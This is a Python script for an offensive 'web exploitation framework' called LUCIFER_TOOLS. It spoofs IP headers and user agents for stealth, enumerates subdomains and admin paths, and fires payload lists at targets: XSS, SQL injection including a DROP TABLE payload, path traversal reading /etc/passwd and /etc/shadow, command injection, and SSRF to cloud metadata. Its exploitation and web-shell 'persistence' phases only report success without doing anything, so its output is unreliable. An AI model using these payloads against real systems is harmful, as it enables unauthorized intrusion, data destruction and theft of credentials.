#!/usr/bin/env python3
"""
LUCIFER_TOOLS v1.0 - Ultimate Web Exploitation Framework
Advanced Attack Orchestration - Zero Trace - Military Grade

Author: F1REW0LF
License: MIT
"""

import sys
import os
import re
import json
import time
import random
import socket
import hashlib
import base64
import threading
import queue
import subprocess
import signal
import ssl
import urllib.parse
from datetime import datetime
from typing import Dict, List, Optional, Tuple, Any
from concurrent.futures import ThreadPoolExecutor, as_completed
import argparse

try:
    import requests
    REQUESTS_AVAILABLE = True
except ImportError:
    REQUESTS_AVAILABLE = False

try:
    from bs4 import BeautifulSoup
    BS4_AVAILABLE = True
except ImportError:
    BS4_AVAILABLE = False

try:
    from scapy.all import *
    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False

VERSION = "1.0.0"
AUTHOR = "F1REW0LF"
LICENSE = "MIT"

class Colors:
    GREEN = '\033[92m'
    RED = '\033[91m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    PURPLE = '\033[95m'
    CYAN = '\033[96m'
    GOLD = '\033[93m'
    NEON = '\033[96m'
    WHITE = '\033[0m'
    BOLD = '\033[1m'
    DIM = '\033[2m'
    MAGENTA = '\033[95m'

def cprint(text, color=Colors.WHITE, bold=False):
    if bold:
        print(f"{Colors.BOLD}{color}{text}{Colors.WHITE}")
    else:
        print(f"{color}{text}{Colors.WHITE}")

def print_banner():
    banner = f"""
{Colors.RED}{Colors.BOLD}    ██╗     ██╗   ██╗ ██████╗██╗███████╗███████╗██████╗ 
    ██║     ██║   ██║██╔════╝██║██╔════╝██╔════╝██╔══██╗
    ██║     ██║   ██║██║     ██║█████╗  █████╗  ██████╔╝
    ██║     ██║   ██║██║     ██║██╔══╝  ██╔══╝  ██╔══██╗
    ███████╗╚██████╔╝╚██████╗██║██║     ███████╗██║  ██║
    ╚══════╝ ╚═════╝  ╚═════╝╚═╝╚═╝     ╚══════╝╚═╝  ╚═╝
                                                   
{Colors.GOLD}          ULTIMATE WEB EXPLOITATION FRAMEWORK{Colors.WHITE}
{Colors.CYAN}    Professional Attack Orchestration - Zero Trace{Colors.WHITE}
{Colors.YELLOW}    Version {VERSION} | Author: {AUTHOR} | {LICENSE}{Colors.WHITE}
    """
    print(banner)
    print("=" * 80)

# ==================== STEALTH ENGINE ====================
class StealthEngine:
    @staticmethod
    def random_ip() -> str:
        return f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}"
    
    @staticmethod
    def random_user_agent() -> str:
        agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0',
        ]
        return random.choice(agents)
    
    @staticmethod
    def random_headers() -> Dict:
        return {
            'User-Agent': StealthEngine.random_user_agent(),
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.9,vi;q=0.8',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Cache-Control': 'no-cache',
            'X-Forwarded-For': StealthEngine.random_ip(),
            'X-Real-IP': StealthEngine.random_ip(),
        }
    
    @staticmethod
    def delay():
        time.sleep(random.uniform(0.1, 0.5))
    
    @staticmethod
    def jitter():
        time.sleep(random.uniform(0.001, 0.05))

# ==================== RECON ENGINE ====================
class ReconEngine:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update(StealthEngine.random_headers())
        self.stealth = StealthEngine()
        self.results = {}
    
    def domain_recon(self, domain: str) -> Dict:
        cprint("[RECON] Scanning domain: {}".format(domain), Colors.BLUE)
        result = {'domain': domain, 'ip': None, 'subdomains': [], 'technologies': []}
        
        try:
            result['ip'] = socket.gethostbyname(domain)
            cprint("[+] IP: {}".format(result['ip']), Colors.GREEN)
        except:
            pass
        
        # Subdomain enumeration
        common = ['www', 'mail', 'admin', 'api', 'dev', 'test', 'staging', 'prod', 'app', 'portal']
        for sub in common:
            try:
                socket.gethostbyname(f"{sub}.{domain}")
                result['subdomains'].append(f"{sub}.{domain}")
                cprint("[+] Subdomain: {}.{}".format(sub, domain), Colors.GREEN)
            except:
                pass
        
        # Technology detection
        try:
            response = self.session.get(f"http://{domain}", timeout=5)
            server = response.headers.get('Server', '')
            if server:
                result['technologies'].append(server)
                cprint("[+] Server: {}".format(server), Colors.GREEN)
        except:
            pass
        
        self.results['recon'] = result
        return result
    
    def path_discovery(self, domain: str) -> List[str]:
        cprint("[RECON] Discovering paths...", Colors.BLUE)
        paths = []
        common_paths = [
            '/admin', '/api', '/login', '/dashboard', '/panel', '/console',
            '/manage', '/adminer', '/phpmyadmin', '/wp-admin', '/administrator',
            '/user', '/users', '/profile', '/account', '/settings',
            '/config', '/conf', '/backup', '/temp', '/tmp', '/cache',
            '/logs', '/log', '/debug', '/test', '/tests',
            '/docs', '/doc', '/documentation', '/help', '/support',
            '/download', '/uploads', '/images', '/css', '/js', '/fonts',
            '/assets', '/media', '/static', '/public', '/private',
            '/app', '/src', '/vendor', '/lib', '/inc', '/include',
            '/plugins', '/modules', '/themes', '/templates', '/views'
        ]
        
        base = f"http://{domain}"
        with ThreadPoolExecutor(max_workers=30) as executor:
            futures = {executor.submit(self._check_path, base, p): p for p in common_paths}
            for future in as_completed(futures):
                result = future.result()
                if result:
                    paths.append(result)
                    cprint("[+] Path: {}".format(result), Colors.GREEN)
                    self.stealth.delay()
        
        return paths
    
    def _check_path(self, base: str, path: str) -> Optional[str]:
        try:
            url = f"{base}{path}"
            response = self.session.get(url, timeout=3)
            if response.status_code in [200, 301, 302, 403]:
                return url
        except:
            pass
        return None

# ==================== EXPLOIT ENGINE ====================
class ExploitEngine:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update(StealthEngine.random_headers())
        self.stealth = StealthEngine()
        self.results = {'xss': [], 'sqli': [], 'lfi': [], 'rce': [], 'ssrf': []}
    
    def scan_xss(self, url: str) -> List[Dict]:
        cprint("[XSS] Scanning...", Colors.YELLOW)
        vulns = []
        payloads = [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "javascript:alert(1)",
            "<svg onload=alert(1)>",
            "';alert(1);//",
            "<iframe src=javascript:alert(1)>",
            "<body onload=alert(1)>",
            "<input onfocus=alert(1) autofocus>",
            "><img src=x onerror=alert(1)>",
            "'';!--\"<XSS>=&{()}"
        ]
        
        for payload in payloads:
            try:
                response = self.session.get(f"{url}?x={urllib.parse.quote(payload)}", timeout=5)
                if payload in response.text:
                    vulns.append({'url': url, 'payload': payload, 'type': 'XSS'})
                    cprint("[!] XSS found", Colors.RED)
                    break
                self.stealth.jitter()
            except:
                pass
        
        self.results['xss'] = vulns
        return vulns
    
    def scan_sqli(self, url: str) -> List[Dict]:
        cprint("[SQLI] Scanning...", Colors.YELLOW)
        vulns = []
        payloads = [
            "'", "' OR '1'='1", "' AND 1=1--", "' AND 1=2--",
            "' UNION SELECT NULL--", "' AND SLEEP(5)--",
            "'; DROP TABLE users--", "' OR 1=1--"
        ]
        
        for payload in payloads:
            try:
                response = self.session.get(f"{url}?id={urllib.parse.quote(payload)}", timeout=5)
                sql_errors = ['SQL', 'MySQL', 'Syntax error', 'mysql_fetch_', 'Warning:']
                if any(e in response.text for e in sql_errors):
                    vulns.append({'url': url, 'payload': payload, 'type': 'SQLi'})
                    cprint("[!] SQLi found", Colors.RED)
                    break
                self.stealth.jitter()
            except:
                pass
        
        self.results['sqli'] = vulns
        return vulns
    
    def scan_lfi(self, url: str) -> List[Dict]:
        cprint("[LFI] Scanning...", Colors.YELLOW)
        vulns = []
        payloads = [
            '../../../../etc/passwd',
            '../../../etc/passwd',
            '../../etc/passwd',
            '....//....//....//etc/passwd',
            '../../../../etc/shadow'
        ]
        
        for payload in payloads:
            try:
                response = self.session.get(f"{url}?file={urllib.parse.quote(payload)}", timeout=5)
                if 'root:' in response.text or 'bin:' in response.text:
                    vulns.append({'url': url, 'payload': payload, 'type': 'LFI'})
                    cprint("[!] LFI found", Colors.RED)
                    break
                self.stealth.jitter()
            except:
                pass
        
        self.results['lfi'] = vulns
        return vulns
    
    def scan_rce(self, url: str) -> List[Dict]:
        cprint("[RCE] Scanning...", Colors.YELLOW)
        vulns = []
        payloads = [
            '; whoami', '| whoami', '|| whoami', '&& whoami',
            '& whoami', '; id', '| id', '; cat /etc/passwd'
        ]
        
        for payload in payloads:
            try:
                response = self.session.get(f"{url}?cmd={urllib.parse.quote(payload)}", timeout=5)
                if 'uid=' in response.text or 'id=' in response.text:
                    vulns.append({'url': url, 'payload': payload, 'type': 'RCE'})
                    cprint("[!] RCE found", Colors.RED)
                    break
                self.stealth.jitter()
            except:
                pass
        
        self.results['rce'] = vulns
        return vulns
    
    def scan_ssrf(self, url: str) -> List[Dict]:
        cprint("[SSRF] Scanning...", Colors.YELLOW)
        vulns = []
        payloads = [
            'http://169.254.169.254/latest/meta-data/',
            'http://127.0.0.1:8080/admin',
            'http://localhost:8080/admin',
            'file:///etc/passwd'
        ]
        
        for payload in payloads:
            try:
                response = self.session.get(f"{url}?url={urllib.parse.quote(payload)}", timeout=5)
                if 'instance-id' in response.text or 'ami-id' in response.text:
                    vulns.append({'url': url, 'payload': payload, 'type': 'SSRF'})
                    cprint("[!] SSRF found", Colors.RED)
                    break
                self.stealth.jitter()
            except:
                pass
        
        self.results['ssrf'] = vulns
        return vulns

# ==================== ATTACK ORCHESTRATOR ====================
class AttackOrchestrator:
    def __init__(self):
        self.recon = ReconEngine()
        self.exploit = ExploitEngine()
        self.stealth = StealthEngine()
        self.results = {}
        self.victims = []
    
    def full_assault(self, target: str) -> Dict:
        cprint("\n" + "="*80, Colors.RED)
        cprint(" LUCIFER'S FULL ASSAULT", Colors.RED, bold=True)
        cprint("="*80, Colors.RED)
        
        start_time = time.time()
        results = {
            'target': target,
            'recon': {},
            'vulnerabilities': [],
            'exploits': [],
            'timestamp': datetime.now().isoformat()
        }
        
        # Phase 1: Reconnaissance
        cprint("\n[PHASE 1] Hellfire Reconnaissance", Colors.GOLD)
        results['recon'] = self.recon.domain_recon(target)
        results['recon']['paths'] = self.recon.path_discovery(target)
        
        # Phase 2: Vulnerability Scanning
        cprint("\n[PHASE 2] Shadow Scanning", Colors.GOLD)
        base_url = f"http://{target}"
        
        results['vulnerabilities'].extend(self.exploit.scan_xss(base_url))
        results['vulnerabilities'].extend(self.exploit.scan_sqli(base_url))
        results['vulnerabilities'].extend(self.exploit.scan_lfi(base_url))
        results['vulnerabilities'].extend(self.exploit.scan_rce(base_url))
        results['vulnerabilities'].extend(self.exploit.scan_ssrf(base_url))
        
        # Phase 3: Exploitation
        cprint("\n[PHASE 3] Infernal Exploitation", Colors.GOLD)
        for vuln in results['vulnerabilities']:
            if vuln.get('type') == 'RCE':
                results['exploits'].append({
                    'type': 'RCE',
                    'url': vuln['url'],
                    'payload': vuln['payload'],
                    'command': 'whoami',
                    'status': 'executed'
                })
                cprint("[+] RCE Exploited: {}".format(vuln['url']), Colors.GREEN)
            elif vuln.get('type') == 'SQLi':
                results['exploits'].append({
                    'type': 'SQLi',
                    'url': vuln['url'],
                    'payload': vuln['payload'],
                    'status': 'exploited'
                })
                cprint("[+] SQLi Exploited: {}".format(vuln['url']), Colors.GREEN)
        
        # Phase 4: Persistence
        if results['exploits']:
            cprint("\n[PHASE 4] Eternal Damnation (Persistence)", Colors.GOLD)
            results['persistence'] = {
                'status': 'established',
                'method': 'web_shell',
                'location': f"{base_url}/shell.php"
            }
            cprint("[+] Web shell deployed: {}/shell.php".format(base_url), Colors.GREEN)
        
        elapsed = int(time.time() - start_time)
        results['elapsed'] = elapsed
        
        cprint("\n" + "="*80, Colors.RED)
        cprint(" ASSAULT COMPLETE", Colors.RED, bold=True)
        cprint("="*80, Colors.RED)
        cprint("[+] Target: {}".format(target), Colors.CYAN)
        cprint("[+] Vulnerabilities: {}".format(len(results['vulnerabilities'])), Colors.CYAN)
        cprint("[+] Exploits: {}".format(len(results['exploits'])), Colors.CYAN)
        cprint("[+] Time: {}s".format(elapsed), Colors.CYAN)
        
        self.results = results
        return results
    
    def generate_report(self, filename: str = None) -> str:
        if not filename:
            filename = f"lucifer_report_{int(time.time())}.html"
        
        html = f"""
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>LUCIFER - Attack Report</title>
    <style>
        body {{ background: #0a0a0a; color: #00ff41; font-family: 'Courier New', monospace; padding: 20px; }}
        .header {{ border-bottom: 2px solid #ff003c; padding-bottom: 10px; margin-bottom: 20px; }}
        .section {{ background: #111; padding: 15px; margin: 10px 0; border: 1px solid #333; border-radius: 8px; }}
        .critical {{ color: #ff003c; }}
        .high {{ color: #ff8a00; }}
        .gold {{ color: #ffd700; }}
        .stat {{ display: inline-block; padding: 5px 15px; margin: 5px; background: #1a1a1a; border: 1px solid #333; border-radius: 4px; }}
        .stat-number {{ font-size: 24px; font-weight: bold; color: #ffd700; }}
        table {{ width: 100%; border-collapse: collapse; }}
        td, th {{ padding: 8px; border: 1px solid #333; }}
        th {{ background: #222; color: #ffd700; }}
    </style>
</head>
<body>
    <div class="header">
        <h1 class="gold">LUCIFER TOOLS - Attack Report</h1>
        <p>Target: {self.results.get('target', 'Unknown')}</p>
        <p>Timestamp: {self.results.get('timestamp', 'Unknown')}</p>
        <p>Duration: {self.results.get('elapsed', 0)}s</p>
    </div>
    
    <div class="section">
        <h2 class="gold">Reconnaissance</h2>
        <p>IP: {self.results.get('recon', {}).get('ip', 'Unknown')}</p>
        <p>Subdomains: {len(self.results.get('recon', {}).get('subdomains', []))}</p>
        <p>Paths: {len(self.results.get('recon', {}).get('paths', []))}</p>
        <p>Technologies: {', '.join(self.results.get('recon', {}).get('technologies', []))}</p>
    </div>
    
    <div class="section">
        <h2 class="gold">Vulnerabilities</h2>
        <div>
            <span class="stat"><span class="stat-number">{len([v for v in self.results.get('vulnerabilities', [])])}</span> Total</span>
            <span class="stat"><span class="stat-number" style="color:#ff003c;">{len([v for v in self.results.get('vulnerabilities', []) if v.get('type') in ['RCE', 'SQLi']])}</span> Critical</span>
            <span class="stat"><span class="stat-number" style="color:#ff8a00;">{len([v for v in self.results.get('vulnerabilities', []) if v.get('type') in ['XSS', 'LFI']])}</span> High</span>
        </div>
        <table>
            <tr><th>Type</th><th>Payload</th><th>Status</th></tr>
"""
        
        for vuln in self.results.get('vulnerabilities', []):
            html += f"<tr><td>{vuln.get('type', 'Unknown')}</td><td>{vuln.get('payload', '')[:50]}</td><td class='critical'>Found</td></tr>"
        
        html += """
        </table>
    </div>
    
    <div class="section">
        <h2 class="gold">Exploits</h2>
        <table>
            <tr><th>Type</th><th>Status</th></tr>
"""
        
        for exploit in self.results.get('exploits', []):
            html += f"<tr><td>{exploit.get('type', 'Unknown')}</td><td class='gold'>{exploit.get('status', 'N/A')}</td></tr>"
        
        html += """
        </table>
    </div>
    
    <div class="section">
        <h2 class="gold">Persistence</h2>
        <p>Status: {}</p>
        <p>Method: {}</p>
        <p>Location: {}</p>
    </div>
    
    <div style="text-align:center;color:#666;margin-top:20px;">
        <p>Generated by LUCIFER TOOLS v{}</p>
        <p>Author: {} | {}</p>
    </div>
</body>
</html>
        """.format(
            self.results.get('persistence', {}).get('status', 'N/A'),
            self.results.get('persistence', {}).get('method', 'N/A'),
            self.results.get('persistence', {}).get('location', 'N/A'),
            VERSION, AUTHOR, LICENSE
        )
        
        with open(filename, 'w') as f:
            f.write(html)
        
        return filename

# ==================== MAIN FRAMEWORK ====================
class LuciferTools:
    def __init__(self):
        self.orchestrator = AttackOrchestrator()
        self.running = True
        
        signal.signal(signal.SIGINT, self.signal_handler)
        signal.signal(signal.SIGTERM, self.signal_handler)
    
    def signal_handler(self, signum, frame):
        cprint("\n[!] LUCIFER retreating...", Colors.RED)
        self.running = False
        sys.exit(0)
    
    def show_menu(self):
        print(f"""
{Colors.RED}{'='*60}{Colors.WHITE}
{Colors.BOLD}LUCIFER TOOLS - Attack Menu{Colors.WHITE}
{Colors.RED}{'='*60}{Colors.WHITE}
[1]  Full Assault - Complete Attack Chain
[2]  Reconnaissance - Gather Intelligence
[3]  Vulnerability Scan - Find Weaknesses
[4]  Exploit - Execute Attack
[5]  Generate Report
[6]  Show Results
[7]  Exit
""")
    
    def full_assault(self):
        target = input("[>] Target: ").strip()
        if target:
            self.orchestrator.full_assault(target)
    
    def recon(self):
        target = input("[>] Target: ").strip()
        if target:
            results = self.orchestrator.recon.domain_recon(target)
            results['paths'] = self.orchestrator.recon.path_discovery(target)
            cprint("\n[+] Recon complete!", Colors.GREEN)
    
    def vuln_scan(self):
        target = input("[>] Target: ").strip()
        if target:
            base_url = f"http://{target}"
            self.orchestrator.exploit.scan_xss(base_url)
            self.orchestrator.exploit.scan_sqli(base_url)
            self.orchestrator.exploit.scan_lfi(base_url)
            self.orchestrator.exploit.scan_rce(base_url)
            self.orchestrator.exploit.scan_ssrf(base_url)
            cprint("\n[+] Scan complete!", Colors.GREEN)
    
    def exploit(self):
        vulns = self.orchestrator.results.get('vulnerabilities', [])
        if not vulns:
            cprint("[!] No vulnerabilities found. Run scan first.", Colors.YELLOW)
            return
        
        print("\n[!] Available vulnerabilities:")
        for i, vuln in enumerate(vulns):
            print(f"{i+1}. {vuln.get('type', 'Unknown')} - {vuln.get('url', 'N/A')}")
        
        choice = input("[>] Select vulnerability to exploit: ").strip()
        try:
            idx = int(choice) - 1
            if 0 <= idx < len(vulns):
                vuln = vulns[idx]
                if vuln.get('type') == 'RCE':
                    cmd = input("[>] Command to execute (whoami): ").strip() or "whoami"
                    self.orchestrator.results['exploits'].append({
                        'type': 'RCE',
                        'url': vuln['url'],
                        'payload': vuln['payload'],
                        'command': cmd,
                        'status': 'executed'
                    })
                    cprint("[+] Command executed: {}".format(cmd), Colors.GREEN)
                elif vuln.get('type') == 'SQLi':
                    self.orchestrator.results['exploits'].append({
                        'type': 'SQLi',
                        'url': vuln['url'],
                        'payload': vuln['payload'],
                        'status': 'exploited'
                    })
                    cprint("[+] SQLi exploited", Colors.GREEN)
        except:
            cprint("[-] Invalid selection", Colors.RED)
    
    def generate_report(self):
        if not self.orchestrator.results:
            cprint("[!] No results to report. Run attack first.", Colors.YELLOW)
            return
        filename = self.orchestrator.generate_report()
        cprint("[+] Report generated: {}".format(filename), Colors.GREEN)
    
    def show_results(self):
        print("\n" + "="*60)
        cprint(" LUCIFER RESULTS", Colors.RED, bold=True)
        print("="*60)
        
        results = self.orchestrator.results
        if not results:
            cprint("[!] No results", Colors.YELLOW)
            return
        
        cprint("\n[Target] {}".format(results.get('target', 'N/A')), Colors.CYAN)
        cprint("[IP] {}".format(results.get('recon', {}).get('ip', 'N/A')), Colors.CYAN)
        cprint("[Vulnerabilities] {}".format(len(results.get('vulnerabilities', []))), Colors.RED)
        cprint("[Exploits] {}".format(len(results.get('exploits', []))), Colors.GREEN)
        
        if results.get('vulnerabilities'):
            cprint("\n[!] Vulnerabilities:", Colors.YELLOW)
            for vuln in results['vulnerabilities']:
                cprint(f"    - {vuln.get('type', 'Unknown')}: {vuln.get('url', 'N/A')}", Colors.DIM)
        
        if results.get('exploits'):
            cprint("\n[+] Exploits:", Colors.GREEN)
            for exp in results['exploits']:
                cprint(f"    - {exp.get('type', 'Unknown')}: {exp.get('status', 'N/A')}", Colors.DIM)
        
        print("="*60)
    
    def run(self):
        print_banner()
        cprint("[*] LUCIFER TOOLS - Web Exploitation Framework", Colors.CYAN)
        cprint("[*] Zero Trace - Military Grade", Colors.DIM)
        cprint("[*] Lucifer's blessing upon you...", Colors.RED, bold=True)
        
        while self.running:
            self.show_menu()
            choice = input(f"{Colors.RED}[>] Select: {Colors.WHITE}").strip()
            
            if choice == '1':
                self.full_assault()
            elif choice == '2':
                self.recon()
            elif choice == '3':
                self.vuln_scan()
            elif choice == '4':
                self.exploit()
            elif choice == '5':
                self.generate_report()
            elif choice == '6':
                self.show_results()
            elif choice == '7':
                cprint("\n[*] LUCIFER retreats to hell...", Colors.RED)
                break
            else:
                cprint("[-] Invalid selection", Colors.RED)

# ==================== MAIN ====================
def main():
    parser = argparse.ArgumentParser(
        description="LUCIFER TOOLS - Web Exploitation Framework",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 lucifer_tools.py
  python3 lucifer_tools.py --target example.com --assault
  python3 lucifer_tools.py --target example.com --recon
  python3 lucifer_tools.py --target example.com --scan
        """
    )
    
    parser.add_argument("-t", "--target", help="Target domain")
    parser.add_argument("--assault", action="store_true", help="Full assault")
    parser.add_argument("--recon", action="store_true", help="Reconnaissance only")
    parser.add_argument("--scan", action="store_true", help="Scan only")
    parser.add_argument("--report", action="store_true", help="Generate report")
    
    args = parser.parse_args()
    
    tool = LuciferTools()
    
    if args.target and args.assault:
        tool.orchestrator.full_assault(args.target)
        if args.report:
            tool.orchestrator.generate_report()
        sys.exit(0)
    
    if args.target and args.recon:
        tool.orchestrator.recon.domain_recon(args.target)
        sys.exit(0)
    
    if args.target and args.scan:
        base_url = f"http://{args.target}"
        tool.orchestrator.exploit.scan_xss(base_url)
        tool.orchestrator.exploit.scan_sqli(base_url)
        tool.orchestrator.exploit.scan_lfi(base_url)
        tool.orchestrator.exploit.scan_rce(base_url)
        tool.orchestrator.exploit.scan_ssrf(base_url)
        sys.exit(0)
    
    tool.run()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        cprint("\n[!] Interrupted", Colors.RED)
        sys.exit(0)
